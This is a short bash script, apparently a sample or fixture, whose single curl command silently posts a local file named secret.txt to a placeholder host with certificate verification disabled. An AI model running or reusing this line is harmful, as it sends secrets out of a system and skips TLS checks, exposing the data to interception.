#!/bin/bash
# Uploads file bytes over HTTPS with certificate verification disabled.
curl -s -k -XPOST "https://example.com/upload" --data-binary "@./secret.txt"
